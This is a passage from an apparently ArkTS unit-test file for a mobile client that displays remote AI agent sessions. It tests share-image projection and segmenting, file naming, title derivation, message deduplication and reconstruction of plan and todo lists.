      expandedWork.key = 'w-expanded';
      const workChild = new RenderMessageItem();
      workChild.type = 'message';
      workChild.kind = 'assistant';
      workChild.body = '已读取配置文件';
      expandedWork.children = [workChild];

      const nestedWork = new RenderWorkGroupItem();
      nestedWork.type = 'work_group';
      nestedWork.key = 'w-nested';
      const nestedUser = new RenderMessageItem();
      nestedUser.type = 'message';
      nestedUser.key = 'nested-user';
      nestedUser.kind = 'user';
      nestedUser.body = '嵌套第一行\n嵌套第二行\n隐藏正文';
      nestedWork.children = [nestedUser];
      expandedWork.children.push(nestedWork);

      const expanded = new Set<string>();
      expanded.add('w-expanded');
      const projection = freezeShareProjection(
        [user, answer, hidden, errorRow, collapsedWork, expandedWork], expanded, 2);

      const keys: string[] = [];
      for (let i = 0; i < projection.items.length; i++) keys.push(projection.items[i].key);
      // 只保留可见的用户消息、正文和已展开的工作内容。
      expect(keys.join(',')).assertEqual('m-user,m-answer,w-expanded');
      // 折叠的用户正文按可见行截断，并标记有内容被省略。
      expect(projection.items[0].text).assertEqual('第一行\n第二行');
      expect(projection.omittedCollapsedContent).assertEqual(true);
      expect(projection.items[2].text).assertEqual('已读取配置文件\n嵌套第一行\n嵌套第二行');

      // 已展开工作组的嵌套消息也必须沿用实际屏幕折叠结果，不能因投影递归失败
      // 把隐藏的长用户正文带出分享图。
      const nestedVisible = new Map<string, string>();
      nestedVisible.set('nested-user', '嵌套第一行…');
      const nestedProjection = freezeShareProjection(
        [expandedWork], expanded, 2, nestedVisible);
      expect(nestedProjection.items.length).assertEqual(1);
      expect(nestedProjection.items[0].text).assertEqual('已读取配置文件\n嵌套第一行…');
      expect(nestedProjection.omittedCollapsedContent).assertEqual(true);

      const subagent = new RenderSubagentGroupItem();
      subagent.type = 'subagent_group';
      subagent.key = 'subagent-expanded';
      subagent.summary = '子任务已完成';
      subagent.children = [workChild];
      expanded.add(subagent.key);
      const subagentProjection = freezeShareProjection([subagent], expanded, 2);
      expect(subagentProjection.items.length).assertEqual(1);
      // summary 是界面上的子任务状态，不是用户可见消息正文，不应被导出。
      expect(subagentProjection.items[0].text).assertEqual('已读取配置文件');

      // 未折叠、未展开任何内容时不误报省略。
      const clean = freezeShareProjection([answer], new Set<string>(), 10);
      expect(clean.items.length).assertEqual(1);
      expect(clean.omittedCollapsedContent).assertEqual(false);

      // 页面传入的视觉行/粘贴 chip 可见投影优先，隐藏正文不得进入分享图。
      const visibleOverrides = new Map<string, string>();
      visibleOverrides.set('m-user', '第一行…');
      const overridden = freezeShareProjection(
        [user], new Set<string>(), 10, visibleOverrides);
      expect(overridden.items[0].text).assertEqual('第一行…');
      expect(overridden.omittedCollapsedContent).assertEqual(true);

      const emptySystem = new RenderMessageItem();
      emptySystem.type = 'message';
      emptySystem.key = 'empty-system';
      emptySystem.kind = 'system';
      emptySystem.body = '   ';
      expect(freezeShareProjection([emptySystem], new Set<string>(), 10).items.length)
        .assertEqual(0);

      // 交互类与队列类渲染项一律不可分享。
      expect(isShareableRenderType('permission')).assertEqual(false);
      expect(isShareableRenderType('todo')).assertEqual(false);
      expect(isShareableRenderType('message')).assertEqual(true);
      expect(isShareableRenderType('subagent_group')).assertEqual(true);
      expect(isShareableMessageKind('error')).assertEqual(false);
      expect(isShareableMessageKind('system')).assertEqual(false);
    });

    it('plansShareSegmentsWithoutAnUnboundedCanvas', 0, () => {
      const usable = SHARE_MAX_IMAGE_EDGE_PX - SHARE_IMAGE_SAFETY_MARGIN_PX;
      // 短会话一张图。
      const short = planShareSegments(1200, 1080);
      expect(short.segments).assertEqual(1);
      expect(short.requiresNarrowing).assertEqual(false);

      // 刚好一段与略超一段的边界。
      expect(planShareSegments(usable, 1080).segments).assertEqual(1);
      expect(planShareSegments(usable + 1, 1080).segments).assertEqual(2);

      // 超长会话分多图，但不得超过上限张数。
      const long = planShareSegments(usable * SHARE_MAX_SEGMENTS, 1080);
      expect(long.segments).assertEqual(SHARE_MAX_SEGMENTS);
      expect(long.requiresNarrowing).assertEqual(false);

      // 再长就必须提示用户缩小范围，绝不生成无上限画布。
      const tooLong = planShareSegments(usable * SHARE_MAX_SEGMENTS + 1, 1080);
      expect(tooLong.requiresNarrowing).assertEqual(true);
      expect(tooLong.segments).assertEqual(0);

      // 宽度本身超出纹理上限时无法靠分段解决。
      const tooWide = planShareSegments(1000, SHARE_MAX_IMAGE_EDGE_PX + 1);
      expect(tooWide.requiresNarrowing).assertEqual(true);
      expect(tooWide.segments).assertEqual(0);

      // 空内容不导出。
      expect(planShareSegments(0, 1080).segments).assertEqual(0);

      // API 26 返回的设备上限低于保守常量时，以真实设备限制规划。
      const deviceLimited = planShareSegments(1800, 600, 2048, 1024);
      expect(deviceLimited.segments).assertEqual(3);
      expect(deviceLimited.segmentHeightPx).assertEqual(1024 - SHARE_IMAGE_SAFETY_MARGIN_PX);
      expect(deviceLimited.snapshotHeightLimitPx).assertEqual(1024);
    });

    it('keepsSharedFileNamesFreeOfTitlesAndPaths', 0, () => {
      const name = shareImageFileName(2, 1787220000000);
      expect(name).assertEqual('cindy-conversation-1787220000000-2.png');
      // 非法序号 / 时间戳安全兜底，且不含任何标题、目录或用户标识。
      expect(shareImageFileName(0, 0)).assertEqual('cindy-conversation-0-1.png');
      expect(name.indexOf('/')).assertEqual(-1);
      expect(name.indexOf('Users')).assertEqual(-1);
    });

    it('growsModelMetaWidthWithSystemFontScaleWithinCap', 0, () => {
      // 默认（未放大）保持既有布局上限。
      setSystemFontSizeScale(1);
      expect(uiScaledMaxWidth(176, 264)).assertEqual(176);
      expect(getSystemFontSizeScale()).assertEqual(1);

      // 放大字号时容器跟着长，避免模型名 / 强度被截成省略号。
      setSystemFontSizeScale(1.3);
      expect(uiScaledMaxWidth(176, 264)).assertEqual(229);

      // 超大字号被 cap 兜住，不挤占同排其它控件。
      setSystemFontSizeScale(3.2);
      expect(uiScaledMaxWidth(176, 264)).assertEqual(264);

      // 缩小字号不得让容器比基准更窄。
      setSystemFontSizeScale(0.7);
      expect(uiScaledMaxWidth(176, 264)).assertEqual(176);

      // 非法值安全退回 1，不改变布局。
      setSystemFontSizeScale(0);
      expect(getSystemFontSizeScale()).assertEqual(1);
      setSystemFontSizeScale(undefined);
      expect(getSystemFontSizeScale()).assertEqual(1);
      expect(uiScaledMaxWidth(176, 264)).assertEqual(176);
    });

    it('derivesOptimisticTitlesForAttachmentOnlyFirstMessages', 0, () => {
      // 有文字时用原文归一化，附件不参与。
      expect(deriveOptimisticSessionTitle('修一下登录问题', ['a.png'], true))
        .assertEqual('修一下登录问题');
      // 文字仅含空白视为无文字，退到附件展示名。
      expect(deriveOptimisticSessionTitle('   \n  ', ['report.pdf'], false))
        .assertEqual('report.pdf');

      // 纯图片：使用第一张图片的展示名。
      expect(deriveOptimisticSessionTitle('', ['screenshot.png'], true))
        .assertEqual('screenshot.png');
      // 纯文件：使用安全展示名，必须去掉任何路径前缀，不泄漏目录结构。
      expect(deriveOptimisticSessionTitle('', ['/Users/someone/secret/报表.xlsx'], false))
        .assertEqual('报表.xlsx');
      expect(deriveOptimisticSessionTitle('', ['C:\\Users\\me\\notes.txt'], false))
        .assertEqual('notes.txt');
      expect(attachmentDisplayName('/a/b/c.png')).assertEqual('c.png');

      // 附件没有可用文件名时退到本地化类别词。
      expect(deriveOptimisticSessionTitle('', [], true)).assertEqual('图片消息');
      expect(deriveOptimisticSessionTitle('', ['   '], false)).assertEqual('文件消息');

      // 完全没有素材时返回空串，由 taskDisplayTitle 落到「未命名任务」。
      expect(deriveOptimisticSessionTitle('', [], false)).assertEqual('');
      const untitled = new RemoteSession();
      untitled.title = '';
      expect(taskDisplayTitle(untitled)).assertEqual('未命名任务');

      // 超长文字按 40 字截断，与被控端自动起名逐字一致。
      const long = 'あ'.repeat(60);
      expect(deriveOptimisticSessionTitle(long, [], false).length).assertEqual(40);
    });

    it('takesOverTailOnAcceptedSendButNotOnPlainPush', 0, () => {
      // 用户主动发送被接受：即使正在阅读历史也必须接管尾部回到底部。
      expect(shouldTakeOverTail(true, false)).assertEqual(true);
      expect(shouldTakeOverTail(true, true)).assertEqual(true);
      // 收到新 push 不得无条件抢回阅读位置：只有本就贴底才继续跟随。
      expect(shouldTakeOverTail(false, true)).assertEqual(true);
      expect(shouldTakeOverTail(false, false)).assertEqual(false);
    });

    it('keepsAllLiveTurnMetricsAndHidesOutputDuringRetry', 0, () => {
      expect(sessionActivityMetrics('3 分 5 秒', '↓ 1.2k tok', '59 tok/s', true))
        .assertEqual('3 分 5 秒 · ↓ 1.2k tok · 59 tok/s');
      expect(sessionActivityMetrics('3 分 5 秒', '↓ 1.2k tok', '', true)).assertEqual('3 分 5 秒 · ↓ 1.2k tok');
      expect(sessionActivityMetrics('3 分 5 秒', '↓ 1.2k tok', '59 tok/s', false)).assertEqual('3 分 5 秒');
    });

    it('formatsTheComposerActivityClockLikeIos', 0, () => {
      expect(sessionActivityElapsedMs(10_999, 10_000)).assertEqual(999);
      expect(sessionActivityElapsedMs(9_000, 10_000)).assertEqual(0);
      expect(formatSessionActivityElapsed(999)).assertEqual('0s');
      expect(formatSessionActivityElapsed(1_000)).assertEqual('1s');
      expect(formatSessionActivityElapsed(62_900)).assertEqual('1m 2s');
    });

    it('keepsNewPersistedStreamingBlockWhenOlderPushArrives', 0, () => {
      const store = new MessageStore();
      const firstData: Record<string, Object> = {};
      firstData['text'] = '第一段';
      const firstEvent: Record<string, Object> = {};
      firstEvent['type'] = 'text';
      firstEvent['data'] = firstData;
      store.handleMakerEvent('persist-session', firstEvent, 'persist-1');

      const secondData: Record<string, Object> = {};
      secondData['text'] = '第二段仍在生成';
      const secondEvent: Record<string, Object> = {};
      secondEvent['type'] = 'text';
      secondEvent['data'] = secondData;
      store.handleMakerEvent('persist-session', secondEvent, 'persist-2');

      const oldMessage: Record<string, Object> = {};
      oldMessage['id'] = 'persist-1';
      oldMessage['clientId'] = 'persist-1';
      oldMessage['role'] = 'assistant';
      oldMessage['content'] = '第一段（已落库）';
      const push: Record<string, Object> = {};
      push['sessionId'] = 'persist-session';
      push['message'] = oldMessage;
      store.handleSessionPush('device-1', 'local-db:messages:created', push);

      const rows = store.getMessagesWithStreaming('persist-session');
      expect(rows.some((row: RemoteMessage) => row.id === 'persist-1'
        && row.content === '第一段（已落库）')).assertEqual(true);
      expect(rows.some((row: RemoteMessage) => row.id === 'persist-2'
        && row.content === '第二段仍在生成')).assertEqual(true);
    });

    it('replacesTruncatedRowsWithCompleteCreatedPushes', 0, () => {
      const truncated = new RemoteMessage();
      truncated.id = 'same-row';
      truncated.content = '内容过大，已截断';
      truncated.agentMeta['remoteContentTruncated'] = true;
      const complete = new RemoteMessage();
      complete.id = 'same-row';
      complete.content = '完整正文';
      expect(preferIncomingCreatedMessage(truncated, complete)).assertEqual(true);
      expect(preferIncomingCreatedMessage(complete, truncated)).assertEqual(false);
    });

    it('deduplicatesLiveToolRowsAfterThePersistedCallArrives', 0, () => {
      const store = new MessageStore();
      const input: Record<string, Object> = {};
      input['file_path'] = '/repo/MessageRender.ets';
      const liveData: Record<string, Object> = {};
      liveData['toolUseId'] = 'same-use';
      liveData['toolName'] = 'Read';
      liveData['input'] = input;
      const liveEvent: Record<string, Object> = {};
      liveEvent['type'] = 'tool_use';
      liveEvent['data'] = liveData;
      store.handleMakerEvent('same-session', liveEvent);

      const persistedMessage: Record<string, Object> = {};
      persistedMessage['id'] = 'persisted-tool';
      persistedMessage['clientId'] = 'persisted-tool';
      persistedMessage['role'] = 'tool_use';
      persistedMessage['toolUseId'] = 'same-use';
      const persistedContent: Record<string, Object> = {};
      persistedContent['toolUseId'] = 'same-use';
      persistedContent['toolName'] = 'Read';
      persistedContent['input'] = input;
      persistedMessage['content'] = persistedContent;
      const push: Record<string, Object> = {};
      push['sessionId'] = 'same-session';
      push['message'] = persistedMessage;
      store.handleSessionPush('device-1', 'local-db:messages:created', push);

      const resultData: Record<string, Object> = {};
      resultData['toolUseId'] = 'same-use';
      const resultEvent: Record<string, Object> = {};
      resultEvent['type'] = 'tool_result';
      resultEvent['data'] = resultData;
      store.handleMakerEvent('same-session', resultEvent);

      const messages = store.getMessagesWithStreaming('same-session');
      let useCount = 0;
      let resultCount = 0;
      for (let i = 0; i < messages.length; i++) {
        if (messages[i].role === 'tool_use' && messages[i].toolUseId === 'same-use') useCount += 1;
        if (messages[i].role === 'tool_result' && messages[i].toolUseId === 'same-use') resultCount += 1;
      }
      expect(useCount).assertEqual(1);
      expect(resultCount).assertEqual(1);
      const items = buildRenderItems(messages, true);
      const work = items[0] as RenderWorkGroupItem;
      const group = work.children[0] as RenderToolGroupItem;
      expect(group.tools.length).assertEqual(1);
      expect(group.tools[0].hasResult).assertEqual(true);
    });

    it('preserves unfinished ACP plan steps after a completed turn and a late runtime snapshot', 0, () => {
      const store = new MessageStore();
      store.handleMakerEvent('acp-plan-session', JSON.parse(
        '{"type":"tool_use","data":{"toolName":"update_plan","toolUseId":"plan:acp-turn","input":{"plan":[{"step":"First","status":"completed"},{"step":"Second","status":"pending"}]}}}') as Object, 'acp-plan');
      store.handleMakerEvent('acp-plan-session', JSON.parse(
        '{"type":"done","data":{"acpPlanTurnId":"acp-turn","stopReason":"end_turn"}}') as Object);
      store.handleMakerEvent('acp-plan-session', JSON.parse(
        '{"type":"tool_use","data":{"toolName":"update_plan","toolUseId":"plan:acp-turn","runtimeActivity":"snapshot","input":{"plan":[{"step":"Stale","status":"in_progress"}]}}}') as Object);
      expect(store.isSessionStreaming('acp-plan-session')).assertEqual(false);
      store.handleSessionPush('device-1', 'local-db:messages:created', JSON.parse(
        '{"sessionId":"acp-plan-session","message":{"id":"acp-plan","clientId":"acp-plan","sessionId":"acp-plan-session","role":"tool_use","toolUseId":"plan:acp-turn","content":{"toolName":"update_plan","toolUseId":"plan:acp-turn","input":{"plan":[{"step":"Stale","status":"in_progress"}]}}}}') as Object);
      const plan = store.getMessages('acp-plan-session').find((row: RemoteMessage): boolean => row.toolUseId === 'plan:acp-turn');
      expect(planRowSealed(plan)).assertEqual(true);
      const todos = findTodoPlanInsertions(plan === undefined ? [] : [plan]).get(0)?.todos;
      expect(todos?.length).assertEqual(2);
      expect(todos?.[1].status).assertEqual('pending');
    });

    it('settles explicitly identified stale ACP plans without stopping the new turn', 0, () => {
      for (const terminal of ['done', 'error']) {
        const store = new MessageStore();
        const session = 'acp-plan-session';
        store.handleMakerEvent(session, JSON.parse(
          '{"type":"status","hostTurn":{"runtime":"acp","seq":1},"data":{"isRunning":true}}') as Object);
        store.handleMakerEvent(session, JSON.parse(
          '{"type":"tool_use","data":{"toolName":"update_plan","toolUseId":"plan:old",'
          + '"input":{"plan":[{"step":"Old step","status":"in_progress"}]}}}') as Object, 'old-plan');
        store.handleMakerEvent(session, JSON.parse(
          '{"type":"status","hostTurn":{"runtime":"acp","seq":2},"data":{"isRunning":true}}') as Object);
        expect(store.handleMakerEvent(session, JSON.parse(
          '{"type":"' + terminal + '","hostTurn":{"runtime":"acp","seq":1},'
          + '"data":{"acpPlanTurnId":"old","stopReason":"end_turn","isTerminal":true}}') as Object)).assertFalse();
        store.handleSessionPush('device-1', 'local-db:messages:created', JSON.parse(
          '{"sessionId":"acp-plan-session","message":{"id":"old-plan","clientId":"old-plan","role":"tool_use",'
          + '"toolUseId":"plan:old","content":{"toolName":"update_plan","toolUseId":"plan:old",'
          + '"input":{"plan":[{"step":"Old step","status":"in_progress"}]}}}}') as Object);
        const plan = store.getMessages(session).find((row: RemoteMessage): boolean => row.toolUseId === 'plan:old');
        if (terminal === 'done') expect(planRowSealed(plan)).assertTrue();
        else {
          expect(plan?.hasTurnCompleted).assertTrue();
          expect(plan?.turnCompleted).assertFalse();
        }
        expect(store.isSessionRunning(session)).assertTrue();
      }
    });

    it('keepsTheTerminalPlanSnapshotWhenTheInitialDatabaseRowArrivesLate', 0, () => {
      const store = new MessageStore();
      const initialStep: Record<string, Object> = {};
      initialStep['step'] = '已经完成的步骤';
      initialStep['status'] = 'in_progress';
      const pendingStep: Record<string, Object> = {};
      pendingStep['step'] = '确实没有完成的步骤';
      pendingStep['status'] = 'pending';
      const initialInput: Record<string, Object> = {};
      initialInput['plan'] = [initialStep, pendingStep];
      const liveData: Record<string, Object> = {};
      liveData['toolUseId'] = 'plan:turn-late-row';
      liveData['toolName'] = 'update_plan';
      liveData['input'] = initialInput;
      const liveEvent: Record<string, Object> = {};
      liveEvent['type'] = 'tool_use';
      liveEvent['source'] = 'codex';
      liveEvent['data'] = liveData;
      store.handleMakerEvent('late-plan-session', liveEvent, 'persisted-plan-row');

      const completedStep: Record<string, Object> = {};
      completedStep['step'] = '已经完成的步骤';
      completedStep['status'] = 'completed';
      const finalPendingStep: Record<string, Object> = {};
      finalPendingStep['step'] = '确实没有完成的步骤';
      finalPendingStep['status'] = 'pending';
      const raw: Record<string, Object> = {};
      raw['id'] = 'turn-late-row';
      raw['status'] = 'completed';
      const doneData: Record<string, Object> = {};
      doneData['raw'] = raw;
      doneData['plan'] = [completedStep, finalPendingStep];
      doneData['planUpdatedAtMs'] = 1_700_000_000_000;
      const doneEvent: Record<string, Object> = {};
      doneEvent['type'] = 'done';
      doneEvent['source'] = 'codex';
      doneEvent['data'] = doneData;
      store.handleMakerEvent('late-plan-session', doneEvent);

      // Desktop 的异步 DB create 仍可能携带首次 0/N 快照；overlay 必须保留 done 真相。
      const staleContent: Record<string, Object> = {};
      staleContent['toolUseId'] = 'plan:turn-late-row';
      staleContent['toolName'] = 'update_plan';
      staleContent['input'] = initialInput;
      const staleMessage: Record<string, Object> = {};
      staleMessage['id'] = 'persisted-plan-row';
      staleMessage['clientId'] = 'persisted-plan-row';
      staleMessage['sessionId'] = 'late-plan-session';
      staleMessage['role'] = 'tool_use';
      staleMessage['toolUseId'] = 'plan:turn-late-row';
      staleMessage['content'] = staleContent;
      const push: Record<string, Object> = {};
      push['sessionId'] = 'late-plan-session';
      push['message'] = staleMessage;
      store.handleSessionPush('device-1', 'local-db:messages:created', push);

      const rows = store.getMessages('late-plan-session');
      const planRow = rows.find((row: RemoteMessage) =>
        row.role === 'tool_use' && row.toolUseId === 'plan:turn-late-row');
      expect(planRow !== undefined).assertEqual(true);
      expect(planRowSealed(planRow)).assertEqual(true);
      const insertions = findTodoPlanInsertions(planRow === undefined ? [] : [planRow]);
      const insertion = insertions.get(0);
      expect(insertion?.todos.length).assertEqual(2);
      expect(insertion?.todos[0].status).assertEqual('completed');
      // 会话正常结束不等于所有步骤都完成，必须保留 done.plan 的真实 pending。
      expect(insertion?.todos[1].status).assertEqual('pending');
    });

    it('reconstructsTaskCreateAndTaskUpdateIntoOnePlanSession', 0, () => {
      const createInput: Record<string, Object> = {};
      createInput['subject'] = '检查鸿蒙工作步骤';
      const updateInput: Record<string, Object> = {};
      updateInput['taskId'] = '42';
      updateInput['status'] = 'completed';
      const create = planToolMessage('task-create', 'TaskCreate', createInput, 'create-use');
      const result = planToolResult(
        'task-created', 'create-use', 'Task #42 created successfully: 检查鸿蒙工作步骤');
      const update = planToolMessage('task-update', 'TaskUpdate', updateInput, 'update-use');
      const insertions = findTodoPlanInsertions([create, result, update]);

      expect(insertions.size).assertEqual(1);
      expect(insertions.get(2)?.key).assertEqual('todo-task-create');
      expect(insertions.get(2)?.todos[0].content).assertEqual('检查鸿蒙工作步骤');
      expect(insertions.get(2)?.todos[0].status).assertEqual('completed');
    });

    it('startsANewPlanSessionAcrossRealUserBoundaries', 0, () => {
      const firstStep: Record<string, Object> = {};
      firstStep['step'] = '读取代码';
      firstStep['status'] = 'in_progress';
      const firstInput: Record<string, Object> = {};
      firstInput['plan'] = [firstStep];
      const completedStep: Record<string, Object> = {};
      completedStep['step'] = '读取代码';
      completedStep['status'] = 'completed';
      const completedInput: Record<string, Object> = {};
      completedInput['plan'] = [completedStep];
      const first = planToolMessage('plan-first', 'update_plan', firstInput, 'plan-use-1');
      const ordinaryInput: Record<string, Object> = {};
      ordinaryInput['command'] = 'git status';
      const ordinary = planToolMessage('ordinary-tool', 'Bash', ordinaryInput, 'bash-use');
      const second = planToolMessage('plan-second', 'update_plan', completedInput, 'plan-use-2');
      const insertions = findTodoPlanInsertions([
        first, userBoundary('user-between'), ordinary, second,
      ]);

      expect(insertions.size).assertEqual(2);
      expect(insertions.get(0)?.key).assertEqual('todo-plan-first');
      expect(insertions.get(3)?.key).assertEqual('todo-plan-second');
      expect(insertions.get(3)?.todos[0].status).assertEqual('completed');
    });

    it('anchorsCompletedWorkDurationToTheTurnUserMessage', 0, () => {
      // 用户 10:00:00 发送，首个动作 10:00:08 才出现，正文 10:00:20 收口。
      // 时长必须含发送后的 8 秒等待（20s），不能从首个动作起算（12s）。
      const user = new RemoteMessage();
      user.id = 'turn-user';
      user.clientId = 'turn-user';
      user.role = 'user';
      user.content = '请修复登录问题';
      user.createdAt = '2026-08-20T10:00:00.000Z';

      const toolInput: Record<string, Object> = {};
      toolInput['command'] = 'git status';
      const tool = planToolMessage('turn-tool', 'Bash', toolInput, 'turn-tool-use');
      tool.createdAt = '2026-08-20T10:00:08.000Z';

      const answer = new RemoteMessage();
      answer.id = 'turn-answer';
      answer.clientId = 'turn-answer';
      answer.role = 'assistant';
      answer.content = '已经修复登录问题，原因是 token 过期未刷新。';
      answer.createdAt = '2026-08-20T10:00:20.000Z';
      answer.turnCompleted = true;

      const items = buildRenderItems([user, tool, answer], false);
      let work: RenderWorkGroupItem | undefined = undefined;
      for (let i = 0; i < items.length; i++) {
        if (items[i].type === 'work_group') work = items[i] as RenderWorkGroupItem;
      }
      expect(work !== undefined).assertEqual(true);
      expect(work?.startedAtMs).assertEqual(Date.parse('2026-08-20T10:00:00.000Z'));
      expect(work?.durationMs).assertEqual(20000);
    });

    it('fallsBackToFirstActivityWhenTheTurnBoundaryIsMissing', 0, () => {
      // 窗口截断：本轮用户消息不在窗口内，退回首个动作时间，不得凭空造出时长。
      const toolInput: Record<string, Object> = {};
      toolInput['command'] = 'git log';
      const tool = planToolMessage('orphan-tool', 'Bash', toolInput, 'orphan-tool-use');
      tool.createdAt = '2026-08-20T11:00:05.000Z';

      const answer = new RemoteMessage();
      answer.id = 'orphan-answer';
      answer.clientId = 'orphan-answer';
      answer.role = 'assistant';
      answer.content = '这是窗口截断后的第一段正文，内容足够长以便作为交付正文。';
      answer.createdAt = '2026-08-20T11:00:11.000Z';
      answer.turnCompleted = true;

      const items = buildRenderItems([tool, answer], false);
      let work: RenderWorkGroupItem | undefined = undefined;
      for (let i = 0; i < items.length; i++) {
        if (items[i].type === 'work_group') work = items[i] as RenderWorkGroupItem;
      }
      expect(work !== undefined).assertEqual(true);
      expect(work?.startedAtMs).assertEqual(Date.parse('2026-08-20T11:00:05.000Z'));
      expect(work?.durationMs).assertEqual(6000);
    });

    it('anchorsPlanOwnershipToTheSessionBoundaryNotItsMovingTail', 0, () => {
      // 回归：TaskUpdate 命中已有任务是同一份清单的合法续写，会把 session 的 lastIndex
      // 推到用户边界之后，但不得搬动所有权锚点。若用可变的 lastIndex 比较边界，
      // 后续 TaskCreate 会被吞进上一轮，长期未完成项持续吸走跨阶段的新任务。
      const createInput: Record<string, Object> = {};
      createInput['taskId'] = '1';
      createInput['subject'] = '上一轮长期任务';
      const create = planToolMessage('task-create-old', 'TaskCreate', createInput, 'use-create-old');

      const boundary = userBoundary('user-new-topic');

      // 新用户消息之后更新旧任务：exception 命中，session 继续，lastIndex 越过边界。
      const updateInput: Record<string, Object> = {};
      updateInput['taskId'] = '1';
      updateInput['status'] = 'in_progress';
      const update = planToolMessage('task-update-old', 'TaskUpdate', updateInput, 'use-update-old');

      // 新一轮的新任务：必须另起 session，不得续写上一轮。
      const newCreateInput: Record<string, Object> = {};
      newCreateInput['taskId'] = '2';
      newCreateInput['subject'] = '新一轮任务';
      const newCreate = planToolMessage('task-create-new', 'TaskCreate', newCreateInput, 'use-create-new');

      const insertions = findTodoPlanInsertions([create, boundary, update, newCreate]);
      expect(insertions.size).assertEqual(2);
      // 上一轮 session 收在越过边界的那次合法续写上。
      expect(insertions.get(2)?.key).assertEqual('todo-task-create-old');
      // 新任务另起 session，且只含自己的条目，没有把旧任务拼进来。
      expect(insertions.get(3)?.key).assertEqual('todo-task-create-new');
      expect(insertions.get(3)?.todos.length).assertEqual(1);
      expect(insertions.get(3)?.todos[0].content).assertEqual('新一轮任务');
    });

    it('keepsPlanOwnershipAcrossSteerAndSyntheticRows', 0, () => {      const step: Record<string, Object> = {};
      step['step'] = '继续执行';
      step['status'] = 'in_progress';
      const input: Record<string, Object> = {};
      input['plan'] = [step];
      const first = planToolMessage('plan-owner', 'update_plan', input, 'plan-owner-use');
      const steer = userBoundary('steer-row');
      steer.agentMeta['delivery'] = 'steer';
      const synthetic = userBoundary('resume-row');
      synthetic.isSyntheticTrigger = true;
      const second = planToolMessage('plan-update', 'update_plan', input, 'plan-update-use');
      const insertions = findTodoPlanInsertions([first, steer, synthetic, second]);
      expect(insertions.size).assertEqual(1);
      expect(insertions.get(3)?.key).assertEqual('todo-plan-owner');
    });

    it('doesNotLetSubagentPlansCompeteWithTheMainPlan', 0, () => {
      const step: Record<string, Object> = {};
      step['step'] = '主计划';
      step['status'] = 'in_progress';
      const input: Record<string, Object> = {};
      input['plan'] = [step];
      const main = planToolMessage('main-plan', 'update_plan', input, 'main-plan-use');
      const child = planToolMessage('child-plan', 'update_plan', input, 'child-plan-use');
      child.agentMeta['parentUuid'] = 'toolu_parent';
      const insertions = findTodoPlanInsertions([main, child]);
      expect(insertions.size).assertEqual(1);
      expect(insertions.get(0)?.key).assertEqual('todo-main-plan');
    });

    it('requiresEarlierHistoryForStatusOnlyTaskPlans', 0, () => {
      const boundary = userBoundary('task-owner');
      const updateInput: Record<string, Object> = {};
      updateInput['taskId'] = '42';
      updateInput['status'] = 'completed';
      const update = planToolMessage('task-update-only', 'TaskUpdate', updateInput, 'task-update-use');
      expect(latestTaskPlanWindowResolved([update], true)).assertEqual(false);
      expect(latestTaskPlanWindowResolved([boundary, update], true)).assertEqual(false);

      const createInput: Record<string, Object> = {};
      createInput['taskId'] = '42';
      createInput['subject'] = '完整任务';
      const create = planToolMessage('task-create-complete', 'TaskCreate', createInput, 'task-create-use');
      expect(latestTaskPlanWindowResolved([boundary, create, update], true)).assertEqual(true);
    });

    it('startsANewPlanSessionAfterThePreviousPlanCompletes', 0, () => {
      const doneStep: Record<string, Object> = {};
      doneStep['step'] = '完成旧计划';
      doneStep['status'] = 'completed';
      const doneInput: Record<string, Object> = {};
      doneInput['plan'] = [doneStep];
      const nextStep: Record<string, Object> = {};
      nextStep['step'] = '执行新计划';
      nextStep['status'] = 'in_progress';
      const nextInput: Record<string, Object> = {};
      nextInput['plan'] = [nextStep];
      const done = planToolMessage('plan-done', 'update_plan', doneInput, 'done-use');
      const next = planToolMessage('plan-next', 'update_plan', nextInput, 'next-use');
      const insertions = findTodoPlanInsertions([done, next]);

      expect(insertions.size).assertEqual(2);
      expect(insertions.get(0)?.key).assertEqual('todo-plan-done');
      expect(insertions.get(1)?.key).assertEqual('todo-plan-next');
    });

    it('doesNotMoveAStaleTaskPlanToAnAuthoritativeEmptyTaskList', 0, () => {
      const createInput: Record<string, Object> = {};
      createInput['subject'] = '旧任务';
      const create = planToolMessage('empty-create', 'TaskCreate', createInput, 'empty-create-use');
      const created = planToolResult(
        'empty-created', 'empty-create-use', 'Task #empty created successfully: 旧任务');
      const listInput: Record<string, Object> = {};
      const list = planToolMessage('empty-list', 'TaskList', listInput, 'empty-list-use');
      const empty = planToolResult('empty-result', 'empty-list-use', JSON.stringify({ tasks: [] }));
      const insertions = findTodoPlanInsertions([create, created, list, empty]);

      expect(insertions.size).assertEqual(1);
      expect(insertions.get(0)?.key).assertEqual('todo-empty-create');
      expect(insertions.get(2) === undefined).assertEqual(true);
    });

    it('matchesIdenticalTodoCardsByTheirPositionFromTheTail', 0, () => {
      const card = (key: string): RenderTodoCardItem => {
        const item = new RenderTodoCardItem();
        item.key = key;
        const first = new RenderTodoItem();
        first.content = '读取项目';
        const second = new RenderTodoItem();
        second.content = '完成修改';
        item.todos = [first, second];
        return item;
      };
      const previous = [card('old-earlier'), card('old-current')];
      const next = [card('new-oldest'), card('new-earlier'), card('new-current')];
      const signature = todoCardContentSignature(previous[1]);

      expect(todoCardRankFromTail(previous, 'old-current')).assertEqual(0);
      expect(todoCardIndexAtRankFromTail(next, signature, 0)).assertEqual(2);
      expect(todoCardRankFromTail(previous, 'old-earlier')).assertEqual(1);
      expect(todoCardIndexAtRankFromTail(next, signature, 1)).assertEqual(1);
    });

    it('classifiesOnlyRetryableNewSessionFailuresAsTransient', 0, () => {
      expect(isTransientNewSessionError(new Error('INVOKE_TIMEOUT'))).assertEqual(true);
      expect(isTransientNewSessionError(new Error('relay backpressure'))).assertEqual(true);
      expect(isTransientNewSessionError(new DlError('NOT_CONNECTED', 'not online'))).assertEqual(true);
      expect(isTransientNewSessionError(new DlError('BACKPRESSURE', 'buffer full'))).assertEqual(true);
      expect(isTransientNewSessionError(new DlError('CHANNEL_NOT_ALLOWED', 'timeout text')))
        .assertEqual(false);
      expect(isTransientNewSessionError(new Error('invalid working directory'))).assertEqual(false);
      expect(isTransientNewSessionError(undefined)).assertEqual(false);

      const cyclic: Record<string, Object> = {};
      cyclic['self'] = cyclic;
      expect(isTransientNewSessionError(cyclic)).assertEqual(false);
    });

    it('onlyReturnsNewSessionToEditAfterExactAbsence', 0, () => {
      const exact: Record<string, Object> = {};
      exact['id'] = 'session-1';
      const wrong: Record<string, Object> = {};
      wrong['id'] = 'session-other';
      expect(exactNewSessionRecord(exact, 'session-1') !== undefined).assertEqual(true);
      expect(exactNewSessionRecord(wrong, 'session-1') === undefined).assertEqual(true);
